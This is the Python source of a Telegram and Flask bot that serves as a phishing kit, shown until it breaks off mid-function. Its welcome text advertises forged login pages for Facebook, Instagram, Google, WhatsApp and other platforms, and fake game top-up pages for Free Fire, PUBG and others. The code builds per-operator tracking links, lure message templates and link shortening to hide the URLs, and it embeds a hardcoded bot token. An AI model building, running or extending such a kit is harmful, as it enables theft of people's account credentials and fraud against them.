# language: Python, file: bot_server.py, runtime: Python 3, target: Flask + pyTelegramBotAPI
import os
import json
import time
import copy
import base64
import random
import threading
import requests
from datetime import datetime
from flask import Flask, request
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "1919645767:AAHQY6911NN3MfELUdpJcjOhU3f7A07z5sY").strip()
YOUR_ID = 1299049275
IMGBB_API_KEY = os.environ.get("IMGBB_API_KEY", "").strip()
SHOW_INDEX_LOGO_BUTTON = True
SUCCESS_PAGE_IMAGE = "https://i.ibb.co/FbhCf54Q/23220a9d89c69fa3219c71128dd9912b.jpg"

MAIN_PLATFORMS_BTN = "🌐 المنصات"
MAIN_INDEXES_BTN = "🎮 إندكسات الاختراق"
MAIN_HACK_TOOLS_BTN = "💻 أدوات القرصنة"
BACK_MAIN_BTN = "⬅️ رجوع للقائمة الرئيسية"

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

USERS_FILE = "users.json"
INDEX_LOGOS_FILE = "index_logos.json"
BOT_CONFIG_FILE = "bot_config.json"

BOT_MODE = "open"
PENDING_ADMIN_EDIT = {}
BROADCAST_LOCK = threading.Lock()
ACTIVE_BROADCASTS = {}

def load_json_dict(filepath):
    if os.path.exists(filepath):
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, dict) else {}
        except Exception:
            return {}
    return {}

def save_json_dict(filepath, data):
    try:
        with open(filepath, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=4)
    except Exception as e:
        print(f"Error saving {filepath}: {e}")

def load_users():
    return load_json_dict(USERS_FILE)

def save_users(users):
    save_json_dict(USERS_FILE, users)

def load_custom_logos():
    return load_json_dict(INDEX_LOGOS_FILE)

def save_custom_logos(logos):
    save_json_dict(INDEX_LOGOS_FILE, logos)

# ================= المنصات =================
DEFAULT_PLATFORMS = {
    "facebook": {"name": "فيسبوك", "emoji": "📘", "color": "#1877f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #1877f2 0%, transparent 55%), radial-gradient(circle at 80% 30%, #00c6ff 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0a2a66 0%, #070d1a 100%)", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام", "emoji": "📸", "color": "#e1306c", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "bg_blur": "radial-gradient(circle at 18% 22%, #feda75 0%, transparent 50%), radial-gradient(circle at 55% 30%, #fa7e1e 0%, transparent 52%), radial-gradient(circle at 80% 45%, #d62976 0%, transparent 55%), radial-gradient(circle at 35% 85%, #962fbf 0%, #14071f 100%)", "real_url": "https://www.instagram.com"},
    "snapchat": {"name": "سناب شات", "emoji": "👻", "color": "#d4b800", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #fffc00 0%, transparent 55%), radial-gradient(circle at 78% 35%, #ffe600 0%, transparent 55%), radial-gradient(circle at 50% 85%, #b89b00 0%, #1c1803 100%)", "real_url": "https://web.snapchat.com"},
    "telegram": {"name": "تيليجرام", "emoji": "✈️", "color": "#0088cc", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #2aabee 0%, transparent 55%), radial-gradient(circle at 80% 30%, #229ed9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0b4f75 0%, #06141f 100%)", "real_url": "https://web.telegram.org"},
    "tiktok": {"name": "تيك توك", "emoji": "🎵", "color": "#fe2c55", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "bg_blur": "radial-gradient(circle at 22% 25%, #25f4ee 0%, transparent 52%), radial-gradient(circle at 80% 35%, #fe2c55 0%, transparent 55%), radial-gradient(circle at 50% 85%, #ff0050 0%, #09090d 100%)", "real_url": "https://www.tiktok.com"},
    "whatsapp": {"name": "واتساب", "emoji": "💚", "color": "#25d366", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "bg_blur": "radial-gradient(circle at 20% 25%, #25d366 0%, transparent 55%), radial-gradient(circle at 80% 30%, #128c7e 0%, transparent 55%), radial-gradient(circle at 50% 85%, #075e54 0%, #051411 100%)", "real_url": "https://web.whatsapp.com"},
    "twitter": {"name": "تويتر (X)", "emoji": "🐦", "color": "#1da1f2", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #1da1f2 0%, transparent 55%), radial-gradient(circle at 78% 35%, #71c9f8 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0d47a1 0%, #07111e 100%)", "real_url": "https://twitter.com"},
    "youtube": {"name": "يوتيوب", "emoji": "▶️", "color": "#ff0000", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/09/YouTube_full-color_icon_%282017%29.svg", "bg_blur": "radial-gradient(circle at 25% 25%, #ff0000 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff5e3a 0%, transparent 55%), radial-gradient(circle at 50% 85%, #7a0000 0%, #140505 100%)", "real_url": "https://m.youtube.com"},
    "linkedin": {"name": "لينكد إن", "emoji": "💼", "color": "#0a66c2", "logo": "https://upload.wikimedia.org/wikipedia/commons/c/ca/LinkedIn_logo_initials.png", "bg_blur": "radial-gradient(circle at 25% 25%, #0a66c2 0%, transparent 55%), radial-gradient(circle at 80% 35%, #378fe9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #063566 0%, #050d17 100%)", "real_url": "https://www.linkedin.com"},
    "pinterest": {"name": "بنترست", "emoji": "📍", "color": "#e60023", "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Pinterest-logo.png", "bg_blur": "radial-gradient(circle at 25% 25%, #e60023 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff4d6d 0%, transparent 55%), radial-gradient(circle at 50% 85%, #780012 0%, #140407 100%)", "real_url": "https://www.pinterest.com"},
    "google": {"name": "جوجل", "emoji": "🔍", "color": "#4285f4", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/53/Google_%22G%22_Logo.svg", "bg_blur": "radial-gradient(circle at 20% 20%, #4285f4 0%, transparent 48%), radial-gradient(circle at 80% 25%, #ea4335 0%, transparent 48%), radial-gradient(circle at 75% 80%, #fbbc05 0%, transparent 50%), radial-gradient(circle at 25% 80%, #34a853 0%, #0b101b 100%)", "real_url": "https://accounts.google.com"}
}

# ================= الإندكسات الرسمية =================
DEFAULT_INDEXES = {
    "freefire": {"name": "إندكس فري فاير", "short_name": "فري فاير", "emoji": "🔥", "color": "#ff6600", "page_bg": "linear-gradient(160deg, #ff7b00 0%, #d93800 55%, #2b0b00 100%)", "card_bg": "#18100c", "card_border": "#ff6600", "text_color": "#ffffff", "input_bg": "#261913", "input_border": "#5c341e", "reward": "💎 شحن جواهر فري فاير الرسمي", "logo": "", "real_url": "https://reward.ff.garena.com"},
    "pubg": {"name": "إندكس ببجي", "short_name": "ببجي", "emoji": "🎯", "color": "#f59e0b", "page_bg": "linear-gradient(160deg, #272216 0%, #14120c 60%, #090806 100%)", "card_bg": "#17150f", "card_border": "#f59e0b", "text_color": "#ffffff", "input_bg": "#242118", "input_border": "#574923", "reward": "🪙 شحن شدات ببجي موبايل الرسمي (UC)", "logo": "", "real_url": "https://www.midasbuy.com"},
    "codm": {"name": "إندكس كول أوف ديوتي", "short_name": "كول أوف ديوتي", "emoji": "🪖", "color": "#eab308", "page_bg": "linear-gradient(160deg, #3b3007 0%, #181406 60%, #080703 100%)", "card_bg": "#171409", "card_border": "#eab308", "text_color": "#ffffff", "input_bg": "#26210f", "input_border": "#665414", "reward": "💥 شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)", "logo": "", "real_url": "https://www.callofduty.com"},
    "efootball": {"name": "إندكس إي فوتبول", "short_name": "إي فوتبول", "emoji": "⚽", "color": "#2563eb", "page_bg": "linear-gradient(160deg, #1d4ed8 0%, #0f172a 60%, #040814 100%)", "card_bg": "#0b132b", "card_border": "#3b82f6", "text_color": "#ffffff", "input_bg": "#132044", "input_border": "#254a8a", "reward": "🪙 شحن عملات إي فوتبول الرسمي (eFootball Coins)", "logo": "", "real_url": "https://www.konami.com/efootball"},
    "yallaludo": {"name": "إندكس يلا لودو", "short_name": "يلا لودو", "emoji": "🎲", "color": "#7c3aed", "page_bg": "linear-gradient(160deg, #6d28d9 0%, #3b0764 60%, #140524 100%)", "card_bg": "#190c2b", "card_border": "#9333ea", "text_color": "#ffffff", "input_bg": "#271342", "input_border": "#5b21b6", "reward": "💎 شحن ألماس وذهب يلا لودو الرسمي", "logo": "", "real_url": "https://www.yallaludo.com"},
    "billiards": {"name": "إندكس 8Ball Pool بلياردو", "short_name": "8Ball Pool بلياردو", "emoji": "🎱", "color": "#059669", "page_bg": "linear-gradient(160deg, #047857 0%, #064e3b 60%, #021a13 100%)", "card_bg": "#081f18", "card_border": "#10b981", "text_color": "#ffffff", "input_bg": "#0e3026", "input_border": "#1f6650", "reward": "💰 شحن عملات 8Ball Pool بلياردو الرسمي", "logo": "", "real_url": "https://8ballpool.com"}
}

GAME_PACKAGES = {
    "freefire": (
        [("💎 100 جوهرة", "0.99$", "106"), ("💎 310 جواهر", "2.99$", "316"), ("💎 520 جوهرة", "4.99$", "526"), ("💎 1060 جوهرة", "9.99$", "1066"), ("👑 عضوية أسبوعية", "1.99$", "Weekly"), ("👑 عضوية شهرية", "7.99$", "Monthly")],
        "شحن جواهر فري فاير الرسمي"
    ),
    "pubg": (
        [("🪙 60 UC", "0.99$", "60"), ("🪙 325 UC", "4.99$", "325"), ("🪙 660 UC", "9.99$", "660"), ("🪙 1800 UC", "24.99$", "1800"), ("👑 رويال باس", "9.99$", "RP"), ("👑 رويال باس إيليت", "24.99$", "RP+")],
        "شحن شدات ببجي موبايل الرسمي (UC)"
    ),
    "codm": (
        [("💥 80 CP", "0.99$", "80"), ("💥 420 CP", "4.99$", "420"), ("💥 880 CP", "9.99$", "880"), ("💥 2400 CP", "24.99$", "2400"), ("🎖️ باتل باس", "5.99$", "BP"), ("🎖️ باتل باس بلس", "12.99$", "BP+")],
        "شحن نقاط كول أوف ديوتي موبايل الرسمي (CP)"
    ),
    "efootball": (
        [("🪙 130 Coins", "0.99$", "130"), ("🪙 550 Coins", "4.99$", "550"), ("🪙 1040 Coins", "9.99$", "1040"), ("🪙 2130 Coins", "19.99$", "2130"), ("⚽ باقة نادي مميز", "9.99$", "ClubPack"), ("🌟 باقة نجوم الموسم", "14.99$", "SeasonPack")],
        "شحن عملات إي فوتبول الرسمي (eFootball Coins)"
    ),
    "yallaludo": (
        [("💎 90 ألماس", "0.99$", "90"), ("💎 250 ألماس", "2.99$", "250"), ("💎 500 ألماس", "4.99$", "500"), ("💎 1000 ألماس", "9.99$", "1000"), ("🪙 1M ذهب", "1.99$", "1M"), ("🪙 10M ذهب", "9.99$", "10M")],
        "شحن ألماس وذهب يلا لودو الرسمي"
    ),
    "billiards": (
        [("💰 5K كوينز", "0.99$", "5K"), ("💰 15K كوينز", "2.99$", "15K"), ("💰 30K كوينز", "4.99$", "30K"), ("💰 60K كوينز", "9.99$", "60K"), ("👑 عضوية برو", "4.99$", "Pro"), ("👑 عضوية VIP", "9.99$", "VIP")],
        "شحن عملات 8Ball Pool بلياردو الرسمي"
    )
}

DECOY_TEMPLATES = [
    "شوف هذا التقرير السريع قبل ما يقفل الرابط: {url}",
    "تأكيد دخول الجلسة من هنا مباشرة: {url}",
    "رابط الوصول السريع للتحقق اليومي: {url}"
]

DEFAULT_WELCOME_PHOTO = "https://i.ibb.co/LjjzzT1/953f97aa766821f7bd75da0117a12656.jpg"
DEFAULT_WELCOME_CAPTION = (
    "💀 <b>[ 𝗦𝗬𝗦𝗧𝗘𝗠 // 𝗚𝗛𝗢𝗦𝗧 𝗟𝗜𝗡𝗞 ]</b> 💀\n"
    "⚡ <code>[STATUS: ONLINE]</code> • <code>[CIPHER_NODE: 0x7A9F]</code> • <code>[TUNNEL: LOCKED]</code>\n\n"
    "🕶️ <b>منظومة الروابط المزوّرة والصفحات المضلِّلة</b>\n"
    "🕸️ إنشاء واجهات دخول مزيّفة للمنصات والإندكسات بدقة متناهية، مع توجيه المدخلات عبر مسار مشفّر مباشرة إلى وجهتك المحددة.\n\n"
    "📡 <code>0x52 0x45 0x41 0x44 0x59 ➔ 0x45 0x58 0x45 0x43</code>\n"
    "🧬 هذا يوزري للتواصل المباشر: @salahhakers\n"
    "🛡️ اختر القسم المناسب من لوحة الأوامر بالأسفل لبدء العمل 👇"
)

def build_default_config():
    return {
        "bot_mode": "open",
        "photo_url": DEFAULT_WELCOME_PHOTO,
        "caption": DEFAULT_WELCOME_CAPTION,
        "show_index_logo_button": SHOW_INDEX_LOGO_BUTTON,
        "platforms": copy.deepcopy(DEFAULT_PLATFORMS),
        "indexes": copy.deepcopy(DEFAULT_INDEXES)
    }

def load_bot_config():
    cfg = build_default_config()
    saved = load_json_dict(BOT_CONFIG_FILE)
    if saved.get("bot_mode") in {"open", "locked", "maintenance"}:
        cfg["bot_mode"] = saved["bot_mode"]
    if isinstance(saved.get("photo_url"), str) and saved["photo_url"].strip():
        cfg["photo_url"] = saved["photo_url"].strip()
    if isinstance(saved.get("caption"), str) and saved["caption"].strip():
        cfg["caption"] = saved["caption"]
    if isinstance(saved.get("show_index_logo_button"), bool):
        cfg["show_index_logo_button"] = saved["show_index_logo_button"]
    saved_platforms = saved.get("platforms")
    if isinstance(saved_platforms, dict):
        for key, overrides in saved_platforms.items():
            if key in cfg["platforms"] and isinstance(overrides, dict):
                cfg["platforms"][key].update(overrides)
    saved_indexes = saved.get("indexes")
    if isinstance(saved_indexes, dict):
        for key, overrides in saved_indexes.items():
            if key in cfg["indexes"] and isinstance(overrides, dict):
                cfg["indexes"][key].update(overrides)
    custom_logos = load_custom_logos()
    for key, logo_val in custom_logos.items():
        if key in cfg["indexes"] and isinstance(logo_val, str) and logo_val.strip():
            cfg["indexes"][key]["logo"] = logo_val.strip()
    return cfg

def save_bot_config(cfg):
    cfg["bot_mode"] = BOT_MODE
    save_json_dict(BOT_CONFIG_FILE, cfg)
    custom_logos = load_custom_logos()
    for key, info in cfg.get("indexes", {}).items():
        if info.get("logo"):
            custom_logos[key] = info["logo"]
    save_custom_logos(custom_logos)

def set_bot_mode(new_mode):
    global BOT_MODE
    BOT_MODE = new_mode
    cfg = load_bot_config()
    cfg["bot_mode"] = new_mode
    save_bot_config(cfg)

def get_runtime_data():
    cfg = load_bot_config()
    platforms = cfg["platforms"]
    indexes = cfg["indexes"]
    all_items = {**platforms, **indexes}
    return cfg, platforms, indexes, all_items

# ================= الإشعار الجماعي والعداد =================
def get_recipient_ids():
    users = load_users()
    ids = []
    for uid_str in users.keys():
        try:
            uid = int(uid_str)
            if uid != YOUR_ID and uid not in ids:
                ids.append(uid)
        except ValueError:
            continue
    return ids

def build_counter_text(title, sent, failed, total, done=False):
    percent = int((sent + failed) * 100 / total) if total > 0 else 100
    status_line = "✅ اكتمل النشر!" if done else "⏳ جاري النشر..."
    return (
        f"{title}\n"
        f"{status_line}\n\n"
        f"👥 إجمالي المستلمين: <b>{total}</b>\n"
        f"📨 تم الإرسال بنجاح: <b>{sent}</b>\n"
        f"⚠️ فشل / محظور: <b>{failed}</b>\n"
        f"📈 التقدم: <b>{percent}%</b>"
    )

def run_broadcast(admin_chat_id, message_text, title):
    recipients = get_recipient_ids()
    total = len(recipients)
    if total == 0:
        bot.send_message(admin_chat_id, f"{title}\n\nℹ️ لا يوجد مستخدمون مسجلون لإرسال الإشعار إليهم حالياً.", parse_mode="HTML")
        return

    status_msg = bot.send_message(admin_chat_id, build_counter_text(title, 0, 0, total, done=False), parse_mode="HTML")
    sent = 0
    failed = 0
    last_edit_time = 0.0
    edit_interval = 1.2 if total > 25 else 0.5
    update_step = max(1, total // 25)

    for idx, uid in enumerate(recipients, start=1):
        delivered = False
        for attempt in range(2):
            try:
                bot.send_message(uid, message_text, parse_mode="HTML")
                delivered = True
                break
            except Exception as exc:
                err_str = str(exc)
                if "429" in err_str or "Too Many Requests" in err_str:
                    retry_after = 3
                    for token in err_str.split():
                        if token.isdigit():
                            retry_after = min(max(int(token), 1), 15)
                            break
                    if attempt == 0:
                        time.sleep(retry_after)
                        continue
                break

        if delivered:
            sent += 1
        else:
            failed += 1

        now = time.monotonic()
        should_update = (idx == total) or (idx % update_step == 0 and (now - last_edit_time) >= edit_interval)
        if should_update:
            try:
                bot.edit_message_text(
                    chat_id=admin_chat_id,
                    message_id=status_msg.message_id,
                    text=build_counter_text(title, sent, failed, total, done=False),
                    parse_mode="HTML"
                )
                last_edit_time = now
            except Exception:
                pass

        time.sleep(0.045 if total > 20 else 0.02)

    try:
        bot.edit_message_text(
            chat_id=admin_chat_id,
            message_id=status_msg.message_id,
            text=build_counter_text(title, sent, failed, total, done=True),
            parse_mode="HTML"
        )
    except Exception:
        pass

def start_broadcast_async(admin_chat_id, message_text, title, job_key="default"):
    with BROADCAST_LOCK:
        existing = ACTIVE_BROADCASTS.get(job_key)
        if existing and existing.is_alive():
            bot.send_message(admin_chat_id, "⏳ يوجد إشعار جماعي قيد الإرسال حالياً. انتظر حتى ينتهي العداد.", parse_mode="HTML")
            return
        worker = threading.Thread(target=run_broadcast, args=(admin_chat_id, message_text, title), daemon=True)
        ACTIVE_BROADCASTS[job_key] = worker
        worker.start()

# ================= الكيبوردات المقسّمة =================
def build_main_reply_keyboard():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton(MAIN_PLATFORMS_BTN), KeyboardButton(MAIN_INDEXES_BTN))
    kb.row(KeyboardButton(MAIN_HACK_TOOLS_BTN))
    return kb

def build_platforms_reply_keyboard(platforms):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [KeyboardButton(f"{info['emoji']} {info['name']}") for info in platforms.values()]
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_indexes_reply_keyboard(indexes):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [KeyboardButton(f"{info['emoji']} {info['name']}") for info in indexes.values()]
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    kb.row(KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_hack_tools_reply_keyboard():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton("🎲 صيد عشوائي"), KeyboardButton("🎭 تمويه رابط"))
    kb.row(KeyboardButton("🔎 فحص توجيه رابط"), KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_admin_reply_keyboard():
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row(KeyboardButton("🔒 قفل البوت"), KeyboardButton("🔓 فتح البوت"))
    kb.row(KeyboardButton("🚧 وضع الصيانة"), KeyboardButton("📊 الإحصائيات"))
    kb.row(KeyboardButton("📢 إشعار جماعي"), KeyboardButton(BACK_MAIN_BTN))
    return kb

def build_indexes_inline_keyboard(indexes, show_logo_btn=True, prefix="genidx_"):
    kb = InlineKeyboardMarkup(row_width=2)
    buttons = [InlineKeyboardButton(f"{info['emoji']} {info['name']}", callback_data=f"{prefix}{key}") for key, info in indexes.items()]
    for i in range(0, len(buttons), 2):
        kb.row(*buttons[i:i + 2])
    if show_logo_btn and prefix == "genidx_":
        kb.add(InlineKeyboardButton("🖼️ تغيير صورة إندكس", callback_data="picklogo_menu"))
    return kb

def get_effective_logo(page, all_items=None, indexes=None):
    if all_items is None or indexes is None:
        _, _, indexes, all_items = get_runtime_data()
    info = all_items.get(page, {})
    if page in indexes:
        custom_logos = load_custom_logos()
        custom_val = custom_logos.get(page, "").strip()
        if custom_val:
            return custom_val
    return info.get("logo", "").strip()

def encode_payload(page, chat_id):
    data = {"page": page, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try:
        return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except Exception:
        return None

def shorten_url(url):
    try:
        res = requests.get(f"https://tinyurl.com/api-create.php?url={url}", timeout=5)
        if res.status_code == 200:
            return res.text
    except Exception:
        pass
    return url

def build_link_message(page, chat_id, all_items=None):
    if all_items is None:
        _, _, _, all_items = get_runtime_data()
    info = all_items[page]
    token = encode_payload(page, chat_id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    text = (
        f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>\n\n"
        f"{info['emoji']} الهدف: <b>{info['name']}</b>\n\n"
        f"🔗 <code>{long_link}</code>\n\n"
        f"<i>اضغط على (اختصار الرابط) لتمريره عبر رابط مختصر.</i>"
    )
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=long_link))
    kb.add(InlineKeyboardButton("✂️ اختصار الرابط", callback_data=f"short_{page}"))
    return text, kb

def render_badge_html(page, info, is_index=False, all_items=None, indexes=None):
    wrap_style = "background:#ffffff;border:2px solid rgba(255,255,255,0.22);box-shadow:0 4px 12px rgba(0,0,0,0.35);" if is_index else "background:rgba(255,255,255,0.16);border:1px solid rgba(255,255,255,0.35);"
    logo_src = get_effective_logo(page, all_items=all_items, indexes=indexes)
    img_tag = (
        f"<img src=\"{logo_src}\" class='logo' onerror=\"this.style.display='none';document.getElementById('fbEmoji').style.display='inline-block';\">"
        f"<span id='fbEmoji' style='display:none;font-size:44px;line-height:1;'>{info['emoji']}</span>"
        if logo_src else f"<span style='font-size:44px;line-height:1;'>{info['emoji']}</span>"
    )
    return f"<div class='badge-wrap' style='{wrap_style}'>{img_tag}</div>"

def download_telegram_photo_bytes(photo_list):
    file_id = photo_list[-1].file_id
    file_info = bot.get_file(file_id)
    file_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_info.file_path}"
    resp = requests.get(file_url, timeout=15)
    resp.raise_for_status()
    ext = os.path.splitext(file_info.file_path)[1].lower()
    mime = "image/png" if ext == ".png" else "image/jpeg"
    return resp.content, mime

def resolve_uploaded_logo(photo_list):
    raw_bytes, mime = download_telegram_photo_bytes(photo_list)
    b64_str = base64.b64encode(raw_bytes).decode("utf-8")
    if IMGBB_API_KEY:
        try:
            r = requests.post("https://api.imgbb.com/1/upload", data={"key": IMGBB_API_KEY, "image": b64_str}, timeout=20)
            r.raise_for_status()
            direct_url = (r.json().get("data") or {}).get("url", "").strip()
            if direct_url:
                return direct_url, True
        except Exception as e:
            print(f"ImgBB upload failed: {e}")
    return f"data:{mime};base64,{b64_str}", False

def build_admin_inline_keyboard(cfg):
    toggle_label = "👁️ إخفاء زر صورة الإندكس" if cfg.get("show_index_logo_button", True) else "👁️ إظهار زر صورة الإندكس"
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🖼️ تغيير صورة الترحيب", callback_data="adm_set_welcome_photo"),
        InlineKeyboardButton("✍️ تغيير نص الترحيب", callback_data="adm_set_welcome_text"),
        InlineKeyboardButton("🎮 تعديل الإندكسات", callback_data="adm_menu_indexes"),
        InlineKeyboardButton("🌐 تعديل المنصات", callback_data="adm_menu_platforms"),
        InlineKeyboardButton(toggle_label, callback_data="adm_toggle_logo_btn"),
        InlineKeyboardButton("🔄 استعادة الافتراضي", callback_data="adm_reset_default")
    )
    return kb

def send_admin_panel(chat_id):
    cfg, _, _, _ = get_runtime_data()
    btn_status = "ظاهر ✅" if cfg.get("show_index_logo_button", True) else "مخفي 🙈"
    text = f"⚙️ <b>لوحة التحكم الكاملة</b>\n\nيمكنك التحكم بحالة البوت من الكيبورد بالأسفل، أو تعديل إعدادات البوت والروابط والصور من الأزرار التالية 👇\n\n• زر تغيير صورة الإندكس: <b>{btn_status}</b>"
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))

def check_user_access(m, is_callback=False):
    if m.chat.id == YOUR_ID or BOT_MODE == "open":
        return True
    msg = "⛔ عذراً، البوت مغلق حالياً لأمر طارئ." if BOT_MODE == "locked" else "🚧 عذراً، البوت في وضع الصيانة."
    if is_callback:
        try:
            bot.answer_callback_query(m.id, msg)
        except Exception:
            pass
    else:
        bot.send_message(m.chat.id, msg)
    return False

# ================= لوحة التحكم =================
@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in ["لوحة التحكم", "التحكم"] and m.from_user and m.from_user.id == YOUR_ID)
def control_panel(m):
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    bot.send_message(m.chat.id, "⚙️ <b>مرحباً بك في لوحة التحكم</b>\n\nيمكنك التحكم بحالة البوت والإشعارات من الأزرار بالأسفل 👇", parse_mode="HTML", reply_markup=build_admin_reply_keyboard())
    send_admin_panel(m.chat.id)

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📊 الإحصائيات" and m.from_user and m.from_user.id == YOUR_ID)
def show_stats(m):
    count = len(get_recipient_ids())
    bot.send_message(m.chat.id, f"📊 <b>إحصائيات البوت:</b>\n\n👥 عدد المستخدمين المسجلين: <b>{count}</b>", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📢 إشعار جماعي" and m.from_user and m.from_user.id == YOUR_ID)
def prompt_custom_broadcast(m):
    PENDING_ADMIN_EDIT[m.chat.id] = {"action": "custom_broadcast"}
    bot.send_message(m.chat.id, "📢 <b>إرسال إشعار جماعي</b>\n\nأرسل نص الرسالة التي تريد نشرها لجميع المستخدمين مع عداد الإرسال:", parse_mode="HTML")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔒 قفل البوت" and m.from_user and m.from_user.id == YOUR_ID)
def lock_bot(m):
    set_bot_mode("locked")
    bot.send_message(m.chat.id, "🔒 تم قفل البوت. جاري نشر إشعار الغلق الطارئ للمستخدمين...")
    alert_text = (
        "🚨 <b>تنبيه هام // إغلاق طارئ</b>\n\n"
        "🔒 تم غلق البوت مؤقتاً لأمر طارئ.\n"
        "نعتذر عن الإزعاج، وسيتم إعلامكم فور عودة الخدمة."
    )
    start_broadcast_async(m.chat.id, alert_text, "🔒 <b>إشعار غلق البوت لأمر طارئ</b>", job_key="mode_change")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🚧 وضع الصيانة" and m.from_user and m.from_user.id == YOUR_ID)
def maintenance_bot(m):
    set_bot_mode("maintenance")
    bot.send_message(m.chat.id, "🚧 تم تفعيل وضع الصيانة. جاري نشر إشعار الصيانة للمستخدمين...")
    alert_text = (
        "🚧 <b>تنبيه صيانة</b>\n\n"
        "البوت متوقف مؤقتاً لإجراء صيانة طارئة وتحسين الأداء.\n"
        "نشكركم على صبركم."
    )
    start_broadcast_async(m.chat.id, alert_text, "🚧 <b>إشعار وضع الصيانة</b>", job_key="mode_change")

@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔓 فتح البوت" and m.from_user and m.from_user.id == YOUR_ID)
def unlock_bot(m):
    set_bot_mode("open")
    bot.send_message(m.chat.id, "🔓 تم فتح البوت. جاري نشر إشعار عودة البوت للمستخدمين...")
    alert_text = (
        "🔓 <b>تم فتح البوت من جديد</b>\n\n"
        "عادت الخدمات للعمل بشكل طبيعي، يمكنك الآن استخدام البوت مجدداً."
    )
    start_broadcast_async(m.chat.id, alert_text, "🔓 <b>إشعار فتح البوت</b>", job_key="mode_change")

# ================= أوامر التعديل من داخل البوت (للأدمن فقط) =================
@bot.callback_query_handler(func=lambda call: call.data.startswith("adm_"))
def callback_admin_actions(call):
    if call.from_user.id != YOUR_ID:
        bot.answer_callback_query(call.id, "⛔ هذا القسم مخصص للإدارة فقط.")
        return
    chat_id, cfg, platforms, indexes = call.message.chat.id, *get_runtime_data()[:3]
    data = call.data

    if data == "adm_back":
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "↩️ العودة")
        bot.edit_message_text(chat_id=chat_id, message_id=call.message.message_id, text="⚙️ <b>لوحة التحكم الكاملة</b>\n\nاختر القسم لتعديله 👇", parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))
        return

    if data == "adm_set_welcome_photo":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_photo"}
        bot.answer_callback_query(call.id, "🖼️ جاهز")
        bot.send_message(chat_id, "🖼️ أرسل الصورة أو رابطها.", parse_mode="HTML")
        return

    if data == "adm_set_welcome_text":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_text"}
        bot.answer_callback_query(call.id, "✍️ جاهز")
        bot.send_message(chat_id, "✍️ أرسل النص الجديد.", parse_mode="HTML")
        return

    if data == "adm_toggle_logo_btn":
        cfg["show_index_logo_button"] = not cfg.get("show_index_logo_button", True)
        save_bot_config(cfg)
        bot.answer_callback_query(call.id, "تم التبديل ✅")
        bot.edit_message_reply_markup(chat_id=chat_id, message_id=call.message.message_id, reply_markup=build_admin_inline_keyboard(cfg))
        return

    if data == "adm_reset_default":
        set_bot_mode("open")
        save_bot_config(build_default_config())
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "🔄 تمت الاستعادة")
